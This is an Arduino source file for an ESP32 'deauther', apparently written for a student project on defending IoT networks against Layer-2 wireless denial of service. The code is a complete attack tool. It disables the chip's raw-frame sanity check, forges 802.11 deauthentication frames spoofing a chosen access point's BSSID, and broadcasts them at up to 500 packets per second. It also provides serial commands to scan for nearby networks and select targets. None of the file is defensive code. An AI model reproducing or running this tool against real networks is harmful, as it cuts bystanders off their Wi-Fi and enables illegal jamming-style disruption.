/*
 * ESP32 Layer-2 DoS / Deauthentication Attack Node
 * FYP: Defending Legacy IoT Networks Against Layer-2 Wireless DoS
 *
 *   scan                    scan and freeze a list of nearby APs
 *   deauth <idx> [pps]      flood cached AP <idx> (default 20 pps, max 500)
 *   deauth <BSSID> [pps]    flood by MAC, immune to list reordering
 *   stop                    halt and print a summary
 *   status                  show state + counters
 *   help                    reprint this list
 *
 * BUILD NOTE: needs compiler.c.elf.extra_flags=-Wl,-zmuldefs in
 * platform.local.txt, or the library symbol weakened via objcopy.
 */

#include <WiFi.h>
#include <esp_wifi.h>

extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) { return 0; }

typedef struct {
  uint8_t frame_ctrl[2];   // 0xC0 0x00 -> management, subtype 12 (deauth)
  uint8_t duration[2];
  uint8_t dest[6];
  uint8_t src[6];
  uint8_t bssid[6];
  uint8_t seq_ctrl[2];
  uint8_t reason[2];
} __attribute__((packed)) deauth_frame_t;

deauth_frame_t deauth;
const uint8_t  BROADCAST[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

const char* AP_SSID = "ESP32-Deauther";
const char* AP_PASS = "esp32wroom32";

#define LED_PIN 2
#define MAX_APS 40

// ---------------------------------------------------------------------------
// Frozen scan cache - indices stay valid until the next explicit scan
// ---------------------------------------------------------------------------
struct ap_entry_t { uint8_t bssid[6]; char ssid[33]; uint8_t ch; int rssi; };
ap_entry_t aps[MAX_APS];
int        apCount = 0;

bool     attacking  = false;
uint8_t  targetBssid[6];
char     targetSsid[33];
uint8_t  targetCh   = 1;
uint16_t reasonCode = 2;
uint32_t intervalMs = 50;
uint32_t lastSend   = 0;
uint32_t sent       = 0;
uint32_t failed     = 0;
uint32_t startedAt  = 0;

// ---------------------------------------------------------------------------
void printHelp() {
  Serial.println();
  Serial.println("Commands:");
  Serial.println("  scan                  scan + freeze AP list");
  Serial.println("  deauth <idx> [pps]    flood cached AP <idx>");
  Serial.println("  deauth <BSSID> [pps]  flood by MAC, e.g. deauth AA:BB:CC:DD:EE:FF");
  Serial.println("  stop | status | help");
  Serial.println();
}

void printMac(const uint8_t* m) {
  Serial.printf("%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
}

bool parseMac(const char* s, uint8_t* out) {
  unsigned v[6];
  if (sscanf(s, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) return false;
  for (int i = 0; i < 6; i++) out[i] = (uint8_t)v[i];
  return true;
}

void lockChannel() {
  esp_err_t e = esp_wifi_set_channel(targetCh, WIFI_SECOND_CHAN_NONE);
  uint8_t now; wifi_second_chan_t sec;
  esp_wifi_get_channel(&now, &sec);
  Serial.printf("  set_channel=%d, radio on ch %u (target %u)\n", e, now, targetCh);
  if (now != targetCh) Serial.println("  WARNING: radio did not move to target channel");
}

void sendFrame() {
  memcpy(deauth.dest,  BROADCAST,   6);
  memcpy(deauth.src,   targetBssid, 6);
  memcpy(deauth.bssid, targetBssid, 6);
  deauth.reason[0] = reasonCode & 0xFF;
  deauth.reason[1] = (reasonCode >> 8) & 0xFF;
  if (esp_wifi_80211_tx(WIFI_IF_AP, &deauth, sizeof(deauth), false) == ESP_OK) sent++;
  else failed++;
}

void doScan() {
  apCount = 0;
  int n = WiFi.scanNetworks(false, true);   // include hidden
  if (n <= 0) { Serial.println("scan failed / no networks"); return; }

  Serial.printf("%-4s %-26s %-18s %-4s %s\n", "IDX", "SSID", "BSSID", "CH", "RSSI");
  for (int i = 0; i < n && apCount < MAX_APS; i++) {
    ap_entry_t& a = aps[apCount];
    memcpy(a.bssid, WiFi.BSSID(i), 6);
    strncpy(a.ssid, WiFi.SSID(i).c_str(), sizeof(a.ssid) - 1);
    a.ssid[sizeof(a.ssid) - 1] = 0;
    a.ch   = WiFi.channel(i);
    a.rssi = WiFi.RSSI(i);

    Serial.printf("%-4d %-26s %-18s %-4u %d\n",
      apCount, a.ssid, WiFi.BSSIDstr(i).c_str(), a.ch, a.rssi);
    apCount++;
  }
  Serial.printf("%d networks - list frozen, indices valid until next scan\n", apCount);
}

void beginAttack(const uint8_t* bssid, const char* ssid, uint8_t ch, int rssi, uint32_t pps) {
  memcpy(targetBssid, bssid, 6);
  strncpy(targetSsid, ssid, sizeof(targetSsid) - 1);
  targetSsid[sizeof(targetSsid) - 1] = 0;
  targetCh = ch;

  Serial.print("Target: '"); Serial.print(targetSsid);
  Serial.print("'  BSSID "); printMac(targetBssid);
  Serial.printf("  ch %u  rssi %d\n", targetCh, rssi);

  lockChannel();

  intervalMs = 1000 / (pps ? pps : 20);
  if (intervalMs == 0) intervalMs = 1;

  sent = failed = 0;
  lastSend  = 0;
  startedAt = millis();
  attacking = true;
  Serial.printf("Attacking at ~%u pps. Type 'stop' to halt.\n", 1000 / intervalMs);
}

// index -> cache, no re-scan, index cannot drift
void attackByIndex(int idx, uint32_t pps) {
  if (apCount == 0)          { Serial.println("list empty - run 'scan' first"); return; }
  if (idx < 0 || idx >= apCount) { Serial.printf("bad index (0-%d)\n", apCount - 1); return; }
  ap_entry_t& a = aps[idx];
  beginAttack(a.bssid, a.ssid, a.ch, a.rssi, pps);
}

// MAC -> scan once, match by BSSID, so ordering is irrelevant
void attackByMac(const uint8_t* mac, uint32_t pps) {
  Serial.print("Locating "); printMac(mac); Serial.println(" ...");
  int n = WiFi.scanNetworks(false, true);
  for (int i = 0; i < n; i++) {
    if (memcmp(WiFi.BSSID(i), mac, 6) == 0) {
      beginAttack(mac, WiFi.SSID(i).c_str(), WiFi.channel(i), WiFi.RSSI(i), pps);
      return;
    }
  }
  Serial.println("BSSID not found in scan (out of range or on 5 GHz)");
}

void stopAttack() {
  if (!attacking) { Serial.println("not attacking"); return; }
  attacking = false;
  uint32_t secs = (millis() - startedAt) / 1000;
  Serial.printf("Stopped after %us: %u sent, %u failed\n", secs, sent, failed);
  if (secs > 0) Serial.printf("effective rate ~%u pps\n", sent / secs);
}

// ---------------------------------------------------------------------------
void setup() {
  Serial.begin(115200);
  delay(500);

  deauth.frame_ctrl[0] = 0xC0; deauth.frame_ctrl[1] = 0x00;
  deauth.duration[0]   = 0x00; deauth.duration[1]   = 0x00;
  deauth.seq_ctrl[0]   = 0x00; deauth.seq_ctrl[1]   = 0x00;

  if (LED_PIN >= 0) { pinMode(LED_PIN, OUTPUT); digitalWrite(LED_PIN, LOW); }

  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS, 1);
  WiFi.setSleep(false);

  Serial.printf("\nESP32 Deauther ready. frame len = %u bytes\n", (unsigned)sizeof(deauth));
  printHelp();
}

void loop() {
  if (Serial.available()) {
    String cmd = Serial.readStringUntil('\n');
    cmd.trim();

    if (cmd == "scan") {
      doScan();
      if (attacking) lockChannel();
    }
    else if (cmd == "stop")   { stopAttack(); }
    else if (cmd == "status") {
      Serial.printf("attacking=%s  target='%s'  ch=%u  interval=%ums  sent=%u  failed=%u\n",
        attacking ? "yes" : "no", targetSsid, targetCh, intervalMs, sent, failed);
    }
    else if (cmd == "help")   { printHelp(); }
    else if (cmd.startsWith("deauth")) {
      String arg = cmd.substring(6); arg.trim();

      uint32_t pps = 20;
      int sp = arg.indexOf(' ');
      if (sp > 0) { pps = arg.substring(sp + 1).toInt(); arg = arg.substring(0, sp); }
      if (pps == 0)  pps = 20;
      if (pps > 500) pps = 500;

      if (arg.length() == 0) { Serial.println("usage: deauth <idx|BSSID> [pps]"); }
      else if (arg.indexOf(':') >= 0) {
        uint8_t mac[6];
        if (parseMac(arg.c_str(), mac)) attackByMac(mac, pps);
        else Serial.println("malformed BSSID");
      }
      else {
        attackByIndex(arg.toInt(), pps);
      }
    }
    else { Serial.println("unknown command (try 'help')"); }
  }

  if (attacking && (millis() - lastSend >= intervalMs)) {
    lastSend = millis();
    sendFrame();
  }

  if (LED_PIN >= 0) digitalWrite(LED_PIN, attacking ? HIGH : LOW);
}